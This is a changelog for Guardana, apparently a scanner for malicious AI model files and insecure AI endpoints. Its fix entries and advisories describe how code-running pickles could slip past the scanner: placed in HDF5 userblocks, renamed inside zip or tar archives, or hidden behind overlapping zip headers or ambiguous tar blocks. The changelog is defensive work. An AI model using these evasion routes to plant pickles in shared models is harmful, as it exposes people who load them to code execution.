- **Report Keras configs that share a local header as unscanned.** When the `config.json` entry of a `.keras` file pointed to a local header that another zip entry also pointed to, the verdict depended on the CPython version and on the order of the entries: `zipfile` refused the entry on some versions and read it on others, sometimes emitting `UserWarning: Overlapped entries: 'config.json' (possible zip bomb)`. Under `-W error`, that warning stopped the rule and the scan exited `2`. The rule now skips opening the config and reports a `LOW` "Keras model not scanned" finding and an `unexamined_component` coverage shortfall because "its config.json shares a local header with another zip entry, which `zipfile` refuses on some Python versions and reads on others". The rule runs under `-W error` without an overlap warning. The file's first bytes are still checked for the Lambda marker, and a Lambda layer in a stored config still produces a `HIGH` finding. Gate impact: Scans of affected `.keras` files that previously exited `0` may now exit `2`, and so may scans that reported a Lambda layer in such a file's compressed config as a `HIGH` finding (exit `1`). When `config.json` is not opened because the zip's listing is larger than any model's or the config shares a local header, a Lambda marker in the first bytes now triggers both the `HIGH` finding and the `LOW` "Keras model not scanned" finding with its coverage shortfall, so a scan that waives the `HIGH` finding exits `2` instead of `0`.
- **Read pickles saved under other names in zip and tar archives.** `guardana.supply_chain.pickle_opcode` checks all plain and compressed tar members for NPY and pickle `PROTO` starts. It reads on for pickle streams of any protocol under names judged by content, normalizes names as extraction tools write them, and checks link targets under the link's name. In a plain `.zip`, it checks the first 4,096 bytes of up to 10,000 members without model names, within 64 MiB including local headers. The tar limits of 4,096 bytes per member, 10,000 members and 64 MiB apply to names judged by content. First blocks judged by content and compressed members spend the archive's opcode budget. The rule reports nested archives, unreadable judged members and members beyond the bounds as coverage shortfalls. Gate impact: Affected scans that exited `0` now exit `1` for a finding or `2` for a coverage shortfall, with exit `2` for tars over 10,000 members judged by content or for tar or zip links under model names or names judged by content whose targets readers resolve differently, even when the target is clean.
- **Report HDF5 model files that begin with bytes a by-content loader reads as not scanned.** In `.h5`, `.hdf5`, `.hdf`, `.weights` and `.tf` files, `guardana.supply_chain.keras_lambda` now also checks the first 64 KiB of the bytes it already reads for a pickle stream without `PROTO` that imports a callable, an NPY array, a zip, 7z, lz4, zstd or tar archive, a gzip, bzip2, xz, LZMA or zlib stream holding a tar or such a pickle, or a gzip, bzip2 or xz stream that does not decompress. A head that still reads as a pickle at the end of those bytes also counts. It also judges a `.hdf`, `.weights` or `.tf` file that holds no HDF5 signature by these first bytes; no rule read such a file before, so a pickle saved under one of those names scanned clean. The rule reports a `LOW` "Keras model not scanned" finding with the reason "begins with bytes a loader that opens files by content reads as a pickle stream, an array or an archive, whatever follows them" and an `unexamined_component` coverage shortfall. This reason and the `PROTO` one are now reported beside a Lambda finding and beside "not an HDF5 file" instead of being replaced by them, so a waiver of that other finding no longer hides the stream a loader runs first. See `GHSA-8r6p-8wrq-xh7x`. Gate impact: A scan that exited `0` with such a file, including one whose only finding there was a waived Lambda finding, now exits `2` unless another finding fails the policy.

### Security

- **Read pickles saved under other names in zip and tar archives.** This moderate-severity advisory covers `guardana-rules` `<= 1.6.0` and is patched in `1.6.1`. `guardana.supply_chain.pickle_opcode` could miss pickles that a loader reads by content or reaches through an archive link. Affected scans now report findings or coverage shortfalls. ([GHSA-vrxq-jc5r-hvwq](https://github.com/guardana/guardana/security/advisories/GHSA-vrxq-jc5r-hvwq))
- **Report pickles at the start of HDF5 files.** This moderate-severity advisory covers `guardana-rules` `<= 1.6.0` and is patched in `1.6.1`. A protocol 0 or 1 pickle in an HDF5 userblock could scan clean. The rule now checks the leading bytes by content and reports a coverage shortfall that a waiver of a Lambda or missing-signature finding does not hide. ([GHSA-8r6p-8wrq-xh7x](https://github.com/guardana/guardana/security/advisories/GHSA-8r6p-8wrq-xh7x))
- **Report pickles saved as `.h5` or `.hdf5` as not scanned.** This moderate-severity advisory covers `guardana-rules` versions `< 1.6.0` and is patched in `1.6.0`. `guardana.supply_chain.keras_lambda` could count a pickle saved as `model.h5` as examined with no finding. The rule now reports an unexamined component when a whole `.h5` or `.hdf5` file fits in the first 16 MiB and lacks an HDF5 signature, or when a `.h5`, `.hdf5`, `.hdf`, `.weights` or `.tf` file begins with a pickle `PROTO` opcode. ([GHSA-6f6q-phc5-pm7h](https://github.com/guardana/guardana/security/advisories/GHSA-6f6q-phc5-pm7h))

## [1.6.0] - 2026-11-28 — the sixth minor release

### Added

- **Update the built-in MITRE ATLAS catalogue to content release 2026.11 (#416).** ATLAS now publishes monthly content releases in data format v6, and the format 5.6.0 file the catalogue was transcribed from is deprecated. The catalogue records the content release `2026.11` as its `version`, the 2026-11-27 publication date, and the upstream file URL, its SHA-256 and the data format version 6.2.0. It ships with Guardana, and nothing fetches ATLAS at run time. It adds AML.T0085, AML.T0085.002, AML.T0085.003 and AML.T0115.002. `guardana.prompt.system_prompt_leak.canary` adds AML.T0085.003, `guardana.tenancy.cross_tenant_answer` adds AML.T0085, and `guardana.trace.secret_in_tool_argument` adds AML.T0086. All three keep their existing mappings. Catalogue files accept an optional `upstream` mapping (`file`, `sha256`, `format`) and an optional entry key `withdrawn` naming the release that stopped listing the entry. `guardana taxonomy` marks withdrawn entries, prints the upstream file, and names a withdrawn entry's successor; `--format json` adds `upstream` and `withdrawn`. In Python, `guardana.core.taxonomy` adds `ATLAS_T0085`, `ATLAS_T0085_002`, `ATLAS_T0085_003`, `ATLAS_T0115_002`, `withdrawal()` and `UpstreamFile`. Reports, SARIF and JSON show the added references and the updated titles for AML.T0018 ("Manipulate AI Model Artifact") and AML.T0010.005 ("Supply Chain Compromise: AI Agent Tool"). Gate impact: none. `guardana diff` notes that the MITRE-ATLAS catalogue differs between runs from before and after. Rule ids, finding fingerprints and rule digests stay the same, and a filter naming an old id still matches the same rules. A third-party package that registers AML.T0085, AML.T0085.002, AML.T0085.003 or AML.T0115.002 under MITRE-ATLAS through the `guardana.taxonomies` entry point with a different title fails to load with a `TaxonomyError`, and the run reports the failed provider in its errors. Gate impact for such a package: discovery reports the redefinition until the package drops its own registration.
- **Add the opt-in `--require-origin-check` flag for MCP Streamable HTTP endpoints (#417).** The MCP Streamable HTTP specification requires HTTP `403` for requests with an invalid `Origin` header. `guardana probe --mcp <http(s) URL> --require-origin-check` sends a request that the negotiated revision answers without a session, `initialize` for `2025-11-25` or `server/discover` for `2026-07-28`. It sends the control without an `Origin` header and repeats the same request with `Origin: https://<random hex>.invalid` only if the control returns a result. If the foreign-origin request gets HTTP `403`, Guardana sends the same control again without an `Origin` header. Each of these requests goes directly to the named URL without following redirects and carries the `--mcp-token-env` token if configured. A result to the foreign-origin request triggers the high-severity `guardana.mcp.foreign_origin` finding, mapped to `MCP07:2025` and `ASI03:2026`, and fails the run with the default `fail_on` (exit `1`). HTTP `403` on the foreign-origin request passes only if the repeated control returns a result. Any other outcome is inconclusive, records a `demanded_check` coverage shortfall, and ends the run `indeterminate` (exit `2`). The check uses up to three requests, plus one `server/discover` if the revision is still unknown. Each counts against `--max-requests`. `guardana plan probe --mcp <http(s) URL> --require-origin-check` prices four requests without sending any. The flag requires an HTTP(S) `--mcp` URL. A missing URL, an stdio command, or use with `--url`, `--a2a`, `--target`, or `--write-mcp-pin` is refused before any request is sent (exit `3`). In both revisions, tests against servers built with the `mcp` Python SDK pass with DNS rebinding protection enabled and report the finding with it disabled. In Python, `McpServerTarget(url, origin_check=True)` declares `Capability.ORIGIN_CHECK` over HTTP only. `guardana.core.target` adds the runtime-checkable `OriginCheck` protocol (`origin_route`, `origin_route_is_local`, `check_origin`), `OriginAnswer`, `OriginReply`, and the optional `UnredirectedSender` protocol (`send_unredirected`). The check calls only senders that implement `UnredirectedSender` and is inconclusive otherwise. `guardana.core.testing.mcp.ScriptedMcpServer` accepts `origin_status=` to return that status for any request carrying an `Origin` header. It also accepts `refuse_after=N` to answer every JSON-RPC message after the first N with HTTP `403` regardless of its contents. Without the flag, the rule is skipped as `not_applicable`. Gate impact: none without the flag. With it, a result to the foreign-origin request fails the run under the default `fail_on`, and an inconclusive outcome makes the run indeterminate.

### Deprecated

- **Deprecate AML.T0104, AML.T0056 and AML.T0057 as mapping targets (#416).** ATLAS withdrew them in releases 2026.07 and 2026.10. All three remain in the catalogue and stay resolvable in saved runs, baselines and third-party packs. ATLAS names the broader AML.T0115.002 and AML.T0085.003 as successors to AML.T0104 and AML.T0056, respectively. ATLAS names AML.T0085.002 as the successor to AML.T0057, but it covers only conversation context and memory. For AML.T0057 mappings, choose AML.T0085 or the sub-technique that fits what the rule checks. Gate impact: none.

### Fixed

- **Report `.h5` and `.hdf5` files without an HDF5 signature, and HDF5 model files that begin with a pickle `PROTO` opcode, as not scanned (#415).** `guardana.supply_chain.keras_lambda` searched every `.h5` and `.hdf5` file for Lambda markers, so a pickle renamed `model.h5` could count as examined with no finding while the same bytes named `model.keras` were reported as not scanned. The rule now checks the bytes it already reads. If a whole `.h5` or `.hdf5` file fits in the first 16 MiB and the signature is absent at its start and after every userblock, the rule reports a `LOW` "Keras model not scanned" finding with the reason "not an HDF5 file: the HDF5 signature is neither at its start nor after a userblock" and an `unexamined_component` coverage shortfall. The rule also reports a `.h5`, `.hdf5`, `.hdf`, `.weights` or `.tf` file as not scanned if its first bytes are a pickle `PROTO` opcode (`0x80` followed by a protocol byte from `0` to `5`), with the reason "begins with a pickle stream, which a pickle loader reads whatever follows it". This applies even when an HDF5 signature follows in a userblock, because `pickle.load` stops at the end of the pickle stream without reaching the HDF5 data. The separate `pickle_opcode` rule already checks `.bin`, `.model` and files with no suffix by content. A Lambda marker in either kind of file is a `HIGH` finding, and a Git LFS pointer keeps its LFS reason. Gate impact: A scan that exited `0` with such a file now exits `2` (indeterminate) unless another finding fails it.
- **Report every pickle read of an out-of-band buffer as unverified (#342).** `guardana.supply_chain.pickle_opcode` reported a protocol 5 `NEXT_BUFFER` read as unverified only when a numpy array call or a `READONLY_BUFFER` view used the buffer. A pickle that returned the buffer, or passed it to another allowlisted call such as `bytearray`, scanned clean although the buffer's contents are not in the file and `pickle.loads` refuses such a stream without a `buffers=` argument. The rule now records every `NEXT_BUFFER` as unverified, with the reason "reads a buffer passed outside the pickle, whose contents this scanner cannot see", and keeps reading the stream, so a later dangerous import is still a finding. Gate impact: A scan that exited `0` with such a pickle now exits `2` unless another finding fails it. Pickles already reported for a view of such a buffer keep exit `2` and gain a second `LOW` finding.
- **Keep `pydantic` out of fresh `guardana-cli` installs (#387).** The uncapped `typer>=0.27.3` requirement let `pip install guardana-cli` resolve Typer 0.29.x and pull in `pydantic` plus four transitive dependencies. The requirement is now `typer>=0.27.3,<0.29`. Typer 0.28.0, the newest release below 0.29, does not require `pydantic` and passes the CLI test suite. The CLI image and `uv.lock` remain at Typer 0.27.3. No changes to commands, flags, output, or exit codes. Gate impact: none.

## [1.5.0] - 2026-11-28 — the fifth minor release

### Added

- **Add the opt-in `--require-key-check` flag for chat endpoints (#379).** `guardana probe --require-auth --require-key-check` sends a third request with a generated bearer key that cannot be valid after the route refuses the unauthenticated request and returns a completion to the configured key. A completion triggers a critical `guardana.endpoint.unauthenticated_inference` finding. HTTP `401` or `403` preserves the pass. Other outcomes are inconclusive and record a `demanded_check` coverage shortfall. The check uses one to three requests, each counted against `--max-requests` and in run usage. `guardana plan probe --require-auth --require-key-check` prices them without sending anything. In Python, `EndpointTarget(..., inference_access_check=True, inference_key_check=True)` requests the third call. Enabling `inference_key_check` alone raises `ValueError`. The optional, runtime-checkable protocol `guardana.core.target.InvalidKeyCheck` promises no capability. `guardana.core.testing.ScriptedAccessTransport` accepts `invalid_key=`, defaults it to the configured key's reply, and records request keys in `keys`. The rule's title reads "Chat route returns a completion to a caller without a valid credential". The case's assessor is `guardana.endpoint.unauthenticated_inference+invalid-key` with the flag and `guardana.endpoint.unauthenticated_inference` without it. Gate impact: none without the flag. With it, a route that serves any key fails the run (exit `1`) where `--require-auth` alone passes, and an inconclusive third reply makes the run `indeterminate` (exit `2`) unless a finding fails it, whatever `fail_on` says. Between runs with and without the flag, `guardana diff` reports an incomplete comparison and exits `2` in either order, leaving this rule's finding out of the resolved and appeared results.

### Changed

- **Restrict which HTTP statuses count for missing MCP methods (#329).** JSON-RPC `-32601` counted as a missing method at every HTTP status except `401`, `403`, `407`, `408`, `425`, `429` and `5xx`. The same applied to `-32022` naming no older revision on legacy `initialize`. Discovery treated the server as handshake-era and skipped `cache_scope` as `not_applicable` when the server gated its tool listing. Legacy `initialize` treated the server as modern-only and skipped `session_binding` as `not_applicable`. `tasks/list` treated the method as unknown and skipped `task_identity` as `not_offered` on servers declaring no tasks. These errors count only with no HTTP status (stdio) or at HTTP `2xx`, `400`, `404` or `405`. `401` and `403` remain refusals. Outside those cases, `server/discover` fails and legacy `initialize` leaves the offer unknown. Both checks report `inconclusive` with the HTTP status and JSON-RPC error. For `tasks/list`, `task_identity` reports `inconclusive` with the status. When `tasks/list` returned an unknown-method error, `task_identity` counted unread task declarations as empty. It now reports `inconclusive` when it could not read a revision's task declarations, and counts only revisions the server is known not to serve as declaring no tasks. Gate impact: `guardana.mcp.session_binding` and `guardana.mcp.cache_scope` skipped `not_applicable` become `inconclusive`, which may now fail under `monitor`, under `release`, or with `fail_on_inconclusive: true`. `guardana.mcp.task_identity` skipped `not_offered` becomes `inconclusive`, which may now fail under `monitor` and may now pass where only `fail_on_skipped` is set.
- **List pickles with callable imports and plain archives holding models (#350).** `pickle_opcode` read these files without listing them as components, so the component count was too low and runs without the rule could pass with them unread. The inventory now lists `.bin`, `.sav`, `.p`, `.model` and `.dat` files and files with no suffix as `pickle` when a stream without `PROTO` imports a callable with `GLOBAL` or `INST` within the first 64 KiB. It lists a `.zip`, `.tar`, `.tar.gz`, `.tgz`, `.tar.bz2`, `.tbz2`, `.tbz`, `.tar.xz` or `.txz` a file member named as a model, or whose listing cannot finish within bounds as `zip-archive` or `tar-archive` according to their bytes. Gate impact: With `pickle_opcode`, the component count and observations include these files, with findings, verdicts and exit codes unchanged. Without the rule, these files produce one `unexamined_component` shortfall per unread format and the run is `indeterminate` (exit `2`) unless a finding fails it.
- **Read pickled dtype layouts and flag allocations with unset contents (#342).** `guardana.supply_chain.pickle_opcode` left structured and subarray dtype layouts unread and accepted allocations with unset contents as clean. It reads dtype layouts within the limits below, reports out-of-bounds layouts, mismatched item sizes and forged flags as `CRITICAL` findings naming `numpy.dtype.__setstate__`, and marks unreadable layouts, changes that may reach a dtype's fields after `numpy` took them, allocations with unset contents, and unreadable `torch` storage arguments as unverified. Gate impact: A `numpy`-written structured dtype with up to 64 fields reads clean if each field has a text name, any title is text, and no field holds objects. A `numpy`-written subarray dtype reads clean if its base holds no objects. When such a layout was the only open question, the run passes (exit `0`) instead of returning `indeterminate` (exit `2`), unless another finding fails it. A layout reaching outside its item goes from `indeterminate` (exit `2`) to a `CRITICAL` finding (exit `1` under the default policy). Allocating an array or storage whose contents the pickle leaves unset goes from clean (exit `0`) to `indeterminate` (exit `2`) unless another finding fails the run. A change that may reach a dtype's fields after `numpy` took them yields `indeterminate` (exit `2`).

## [1.4.2] - 2026-11-26 — the ninth patch release

### Changed

- **Update collector, development and workflow dependencies without changing package behaviour.** In `uv.lock` and the collector image's `deploy/docker/collector-requirements.txt`, regenerated from `uv.lock`, `fastapi` moves from `0.162.5` to `0.165.0` and `pydantic` from `2.14.3` to `2.14.4` (`pydantic-core` from `2.50.4` to `2.50.5`). `guardana-server` now requires `fastapi>=0.165.0` and `pydantic>=2.14.4`. Development-only updates are the test dependency `a2a-sdk[http-server]` to `1.3.1`, `import-linter` to `2.17` and `types-pyyaml` to `6.0.12.20261122`. Workflows and the composite action in `action.yml` use `astral-sh/setup-uv` `v10.4.0`, and the Scorecard workflow uses `ossf/scorecard-action` `v2.6.0`; the composite action's inputs are unchanged. No package is added to or removed from `uv.lock`. These updates came from Dependabot pull requests #367, #384, #385, #386, #388, #389 and #390. `typer` stays at `0.27.3`: `0.29` requires `pydantic`, which would add five packages to every `guardana-cli` install and to the CLI image, so #387 stays open. Gate impact: none.

### Fixed

- **Report zip entries that share a local header as unverified (#347).** A model zip with duplicate references to a local header could exit `0` without a finding and print `UserWarning: Overlapped entries: ... (possible zip bomb)` to stderr on CPython 3.12 and later. On 3.11, it exited `2` with an unread-member result. On 3.12, `-W error` kept the rule from running. The rule now reports the affected entries as unread without opening them on CPython 3.11 through 3.14. It reads the other entries, emits no overlap warning, and runs under `-W error`. The existing walk-check result for `bundle.zip` and the refusal of members whose sizes extend into the next local header still apply. Gate impact: A zip named as a model that exited `0` on CPython 3.12 or later because of this overlap now exits `2`.
- **Keep listing compressed tar headers after the pickle opcode bound (#346).** Reaching the archive's opcode bound inside a member stopped the header listing. A later `torch.package` Python source member could be missed, leaving only an unverified result. The rule now lists the remaining headers so it can also check for shipped Python source, members at or below a link, and model formats it cannot open inside archives. It still skips member data after the bound and reports the member that reached it as unverified. Compressed tars give the same results as plain `.tar` archives regardless of member order. Gate impact: A compressed tar that exited `2` and missed a `CRITICAL` finding for later shipped Python source now exits `1`, and later headers can also add unverified results for links or unread model formats.
- **Reuse formatted import names across pickle memo references (#344).** The rule kept a formatted string for every occurrence of a non-allowlisted import, so repeated references to a long name could make a scan use far more memory and time than the file size. The rule now judges and formats each distinct global once per pickle read and reuses that string and that judgement for every repeat. Findings, summaries, and exit codes stay the same. The reproduced file still yields one `CRITICAL` finding naming the callable. Gate impact: None.
- **Count files read by the pickle rule as examined (#348).** For a `.bin`, `.dat`, `.sav`, `.p`, `.model`, or suffixless file listed because it starts with a protocol 2 to 5 `PROTO` opcode, the rule could read the file and reject it as a pickle, yet the scan would exit `2` and report `1 pickle model component(s) that no rule which ran reads: weights.bin`. The rule now counts each such file it reads as examined. A file whose header is followed by a byte that every unpickler rejects as an opcode exits `0` without a finding. If no rule that reads pickle runs, the scan still reports the component as unexamined and exits `2`. Gate impact: A run that exited `2` solely because of such a file can now exit `0`.
- **Keep model files identified by content in the scan.** `guardana scan` checks the first bytes of files matched by `.guardanaignore` that end in `.bin`, `.sav`, `.p`, `.model` or `.dat`, or have no suffix. It keeps zip, tar, NPY, 7z, lz4 and zstd files, compressed streams that fail decompression or decompress to a tar or a pickle that imports a callable, and pickles of any protocol that import a callable. For links to files inside the scanned directory, it checks the destination's bytes. Kept files are scanned and reported in `Scope` in the terminal and `scope.kept_models` in the saved run. See `GHSA-g57j-6gc3-qf49`. Under these names, a text file reads as a protocol 0 pickle if its first line starts with `c` and its first two lines spell a dotted name. For example, `coverage` followed by `htmlcov` reads as an import of `overage.htmlcov`. The scan already reported these files when unignored and now reports them when `.guardanaignore` matches them. Exclude them with the profile's `rules.paths_exclude`. Gate impact: A scan that previously passed because `.guardanaignore` excluded a file can now fail (exit `1`) or be `indeterminate` (exit `2`) when it reads that file.
- **Report zip members that decode to more or different bytes than declared.** In every zip `guardana.supply_chain.pickle_opcode` reads, it decodes each deflate, bzip2 or LZMA member it reads whole a second time. A mismatch produces a `LOW` "Unscanned model file" finding and an `unexamined_component` coverage shortfall. Members that decode to the declared bytes and match their CRC-32 are read as before. See `GHSA-7v4g-xx98-92pg`. Gate impact: A scan that previously passed now exits `2` when it encounters such a mismatch, unless another finding fails the policy.

## [1.4.1] - 2026-11-25 — the eighth patch release

### Fixed

- **Report unread zstd files and check streamed zip members (#341).** `guardana.supply_chain.pickle_opcode` reports zstd data as unread on every Python version in files named as zstd tars (`.tar.zst`, `.tar.zstd`, `.tzst`), suffixless files, `.dat` files, files named by the codec alone (`bundle.zst`), and model, archive or compressed-file names followed by `.zst` or `.zstd` (`model.pkl.zst`, `bundle.zip.zst`). A `LOW` "Unscanned model file" finding and an `unexamined_component` coverage shortfall name the file. These files previously scanned clean even when `tar` decompressed them to a pickle that could run code on load. `tar` reads `bundle.zip.zst` as the zip inside. A scanned target's `.guardanaignore` no longer excludes `.zst`, `.zstd`, `.tzst` or `.package` files. Only the profile's `rules.paths_exclude` can exclude them. The rule also reports zip members compressed with zstd (method 93) as unread on every Python version. Python's `zipfile` decodes these members from 3.14 on. On earlier Python versions, the rule previously skipped such a member of a `.zip` when the member was not named as a model. For zip checks that follow local headers (`.zip`, no suffix or a tar name), the rule now decodes streamed bzip2 and LZMA members to find where their data ends. It previously reported them as unread. It now reports streamed deflate, bzip2 or LZMA members as unread when they decode to different bytes than their directory entries declare. `zipfile` stops at the declared size. A streaming reader writes every decoded byte. Gate impact: Runs may now be `indeterminate` (exit `2`) for these zstd files and zip members or streamed members with mismatched data, fail (exit `1`) for a streamed bzip2 or LZMA zip holding a pickle that imports a non-allowlisted callable, or pass (exit `0`) for a clean streamed bzip2 or LZMA zip that was `indeterminate`.
- **Scan `.package` archives and narrow pickle checks in model zips (#340).** The rule now opens a `torch.package` saved as `.package` like a model zip and reports the Python source it ships. It reports a `.package` inside another zip or tar as an unread nested archive. The rule still skips packages with unrecognized names such as `model.txt` (`docs/product-status.md`). A zip read as a model skips pickle checks on `.data/extern_modules` and `.py` records unless they start with an NPY header or a pickle `PROTO` opcode (protocol 2 or later). `PackageImporter` reads `.data/extern_modules` as module names and imports `.py` records as source, which the rule already reports. TorchScript compiles its `code/*.py` records. These records previously produced false `CRITICAL` import findings such as `ollections.torch._utils`. A protocol 0 or 1 pickle stored as such a record, which no `torch` loader unpickles, is no longer reported. Gate impact: Runs may now be `indeterminate` (exit `2`) for a `.package` inside another archive, fail (exit `1`) for a `.package` that ships Python source or imports a non-allowlisted callable even if the target's `.guardanaignore` matched it, or pass (exit `0`) for an otherwise clean `torch.package` or TorchScript zip that previously failed on its `.data/extern_modules` or `code/*.py` records.

## [1.4.0] - 2026-11-21 — the fourth minor release

### Added

- **Add the opt-in `--require-auth` check for chat endpoints (#373).** `guardana probe --require-auth` runs the rule `guardana.endpoint.unauthenticated_inference`, mapped to `LLM10:2025`, `LLM06:2026` and `AML.T0040`. It sends a short, non-streaming chat completions request without a credential. A completion triggers a critical finding. After HTTP `401` or `403`, it repeats the request with the bearer key from `--api-key-env`. A completion from that control gives a pass. Other outcomes are inconclusive. The check uses one or two requests, each counted against `--max-requests` and in run usage; `guardana plan probe --require-auth` prices them. Without the flag, the rule is skipped as `not_applicable` and the probe reports its usual results. For extension authors, `guardana.core.testing.ScriptedAccessTransport` scripts such a route. Gate impact: none without the flag; with it, a finding fails the run (exit `1`), and an inconclusive or unfinished check makes it `indeterminate` (exit `2`) unless a finding fails it, whatever `fail_on` says.

### Documentation

- **guardana.dev has a new landing page.** It explains each command and component and labels maturity from the product status page. The generated framework grid includes entries with no mapped built-in rule. The page loads resources only from its own host, runs without JavaScript, and stops motion under `prefers-reduced-motion`. Every documentation and notes page shares the landing page's header, footer, colours and light/dark switch. The switch works without JavaScript, and each page opens in the reader's system theme.
- **Mark `guardana probe`, `guardana grade`, `guardana monitor` and deterministic quality suites as stable.** The labels in the README, product status page, usage guides, adoption guide and guardana.dev show readers which checks are suitable for build gates. The stable suite label covers `exact_match`, `contains`, `regex`, `json_valid` and `length`. Only the labels change. The compatibility policy has covered every command, option, argument and exit code since 1.0.0. `guardana analyze-trace`, the collector (`guardana-server`), `guardana case`, repository recipes (`guardana recipe`), `guardana fixtures`, synthetic data for `probe --fixtures` and stateful tool doubles (`guardana.core.doubles`) stay beta. Judge-graded suites (`answered`, `reference_judge`) and judge-error correction stay experimental.

## [1.3.1] - 2026-11-20 — the seventh patch release

### Fixed

- **Recognize `type(None)` in pickles (#351).** `guardana.supply_chain.pickle_opcode` now recognizes `type(None)` as the array-free `NoneType` class and a call to it as `None`. Pickles encode it as `builtins.type` called with `None` (`__builtin__.type` at protocols 0 to 2). Previously, at protocols 0 to 5, the rule treated the result as an unknown object that could be an array. Passing it to an allowlisted callable triggered a `LOW` "Unscanned model file" finding and an `unexamined_component` coverage shortfall. Gate impact: pickles that pass it to an allowlisted callable, such as `collections.defaultdict(type(None))`, or call it now pass (exit `0`) when nothing else is reported. Setting state on it now triggers `CRITICAL` (exit `1`), as for any allowlisted class. Both cases were previously `indeterminate` (exit `2`). Other `type` arguments still yield unknown objects, so `collections.defaultdict(type(1))` exits `2`. The import allowlist still excludes `NoneType`. Imports of `builtins.NoneType` or `__builtin__.NoneType` still trigger `CRITICAL` (exit `1`).
- **Accept Python 2 pickle names for `int` and `str` (#368).** The `guardana.supply_chain.pickle_opcode` rule now accepts `__builtin__.long` and `__builtin__.unicode` as `int` and `str`, respectively, and evaluates calls as calls to those classes. Previously, pickles using these names, which Python 3 writes for `int` and `str` at protocols 0 to 2, received a `CRITICAL` finding and failed (exit `1`). The allowlist still excludes `builtins.long`, `builtins.unicode`, and other Python 2 names remapped on load, including `__builtin__.reduce`, `__builtin__.xrange`, and `__builtin__.basestring`. Gate impact: these pickles now pass (exit `0`) when the scan reports nothing else.
- **Stop concurrent runs promptly on Ctrl-C (#345).** Previously, with `--concurrency` above its default of 1, a Ctrl-C could leave `guardana probe` runs, including MCP and A2A runs, and `monitor` running: rules kept starting until the first rule thread had none left to take, and only then did the run stop. This could happen on any POSIX system, because the operating system may deliver SIGINT to any thread, and a signal delivered to a rule thread did not wake the main thread while it waited in an untimed join. The main thread now waits for rule threads in short timed intervals, so Ctrl-C ends the run at once whichever thread receives SIGINT. An interrupted run still exits `7`. Gate impact: none.

### Documentation

- **Add a generated Threat coverage page.** It groups the built-in rules by threat class and lists their IDs, titles, default severities, and commands for scans, probes, and trace analysis. The generator uses the installed rules and a class file and requires exactly one class per built-in rule. The README and FEATURES.md link to the page so readers can find checks by threat. The README and landing page ask readers to star the repository and point to `guardana probe` with `--fixtures` for tenant-boundary and planted-document checks, which `guardana grade` cannot run. The README clarifies that OWASP references carry editions and that ATLAS technique IDs and NIST attack-class identifiers are unversioned.

## [1.3.0] - 2026-11-18 — the third minor release

### Added

- **Support Python 3.14 across all five packages (#328).** MCP tests now close the HTTP error responses they inspect because Python 3.14 warns when an open response is reclaimed. CI tests Python 3.14, and the CLI and collector images use the matching Python base. The minimum Python version remains 3.11.

### Changed

- **Update collector, CLI image and development dependencies without changing package behaviour.** In `uv.lock` and the collector image's `deploy/docker/collector-requirements.txt`, regenerated from `uv.lock`, `fastapi` moves from `0.162.0` to `0.162.5` and `psycopg[binary]` from `3.3.8` to `3.3.9`. `guardana-server` now requires `fastapi>=0.162.5` and `psycopg[binary]>=3.3.9`. Transitive `markdown-it-py`, required by `rich`, moves from `4.2.0` to `4.3.0` in `uv.lock` and `deploy/docker/cli-requirements.txt`; no Guardana package declares it. The development `docs` group now requires `markdown-it-py>=4.3.0`. Development-only updates include `ruff` to `0.17.5`, `import-linter` to `2.16` (with `grimp` to `3.20`), `hypothesis` to `6.170.15` and `types-pyyaml` to `6.0.12.20261111`. Two nested conditions in `scripts/sitegen/notes.py` become one; the generated site is unchanged. No package is added to or removed from `uv.lock`. These updates came from Dependabot pull requests #352, #353, #355, #356, #357, #358 and #359. Gate impact: none.

### Fixed

- **Treat pickles ending exactly at read bounds as unfinished.** `guardana.supply_chain.pickle_opcode` previously treated that point as the file or member end and read no further. Now it reads files further after the 64 KiB detection read for `.bin`, `.sav`, `.p`, `.model`, `.dat` and suffixless files, including after decompressing their heads. At larger bounds—64 MiB for such files decompressed or archive members, and 512 MiB for such files without decompression—it reports files or members unread past the bound. In legacy `torch.save` tar files, it also reports `storages` and `tensors` members unread when cut at 64 MiB exactly where `torch.load` would read on: after the count pickle or last storage. Pickles ending before the bound and files no longer than it are unaffected. Such files importing a non-allowlisted callable after 64 KiB may now fail (exit `1`). Files or members cut at the larger bounds or described tar points now receive a `LOW` "Unscanned model file" finding and `unexamined_component` coverage shortfall; runs may now be `indeterminate` (exit `2`) unless another finding fails the run's policy.
- **Read a standalone pickle to its end when a `STOP` leaves objects beneath its result (#349).** `guardana.supply_chain.pickle_opcode` previously read past such a `STOP` as an embedded pickle, as `joblib`'s `NumpyArrayWrapper` requires, even when nothing followed it in the file. The read ran out of bytes, so `model.pkl` files such as `\x80\x02K\x01K\x02.` were reported as unscanned with a message suggesting a zip-based container. CPython's `pickle.loads` returns the top object for these bytes, so the rule now ends the pickle at that `STOP`. Embedded pickles followed by more bytes are read as before. Gate impact: these files may now pass (exit `0`) where they were `indeterminate` (exit `2`) when nothing else in them is reported.

## [1.2.4] - 2026-11-15 — the sixth patch release

### Fixed

- **Check archives as GNU `tar` reads them.** `guardana.supply_chain.pickle_opcode` reports files named as archives unread when it finds a block GNU `tar` reads as a header before the first block of zeros, where the rule does not read a tar from the first block or compressed data also starts as a plain tar GNU `tar` accepts. The summary names the block's byte offset. Listed tars, compressed or not, are also reported unread when GNU `tar` and `tarfile` read a checksum field as different numbers. A `LOW` "Unscanned model file" finding and an `unexamined_component` coverage shortfall name the file. Previously, these files could scan clean while GNU `tar` wrote a `model.pkl` importing `os.system` that the rule never read. Honest files can also be reported unread. Seeded synthetic data laid from a 512-byte boundary produced 5 such blocks in 8 MiB of `int64` token ids below 50,257; 13 in 8 MiB of `int64` values below 256; 5 in 64 MiB of `int8` data with half its bytes zero; none in 64 MiB of random bytes or 16 MiB of `float32` values. GNU `tar` `1.35` read the sampled blocks as headers. Gate impact: may now be `indeterminate` (exit `2`) for these files unless another finding fails the run's policy. A file named as an archive that the rule does not read as a tar from its first block is read once more, up to its first block of zeros or the first block GNU `tar` reads as a header.
- **Keep findings for names with lone surrogates.** `guardana.supply_chain.pickle_opcode` computes the digest in its summary so lone surrogates in a callable or source name pass through. Previously, strict UTF-8 encoding failed on these names, recording a check that could not run and losing every finding for the file. Sets without lone surrogates keep their digest, finding fingerprints, baselines and waivers. Human, JSON, SARIF and JUnit output already writes lone surrogates as `U+FFFD`. Gate impact: may now fail (exit `1`) where the run was `indeterminate` (exit `2`), or passed under `fail_on_error: false`.
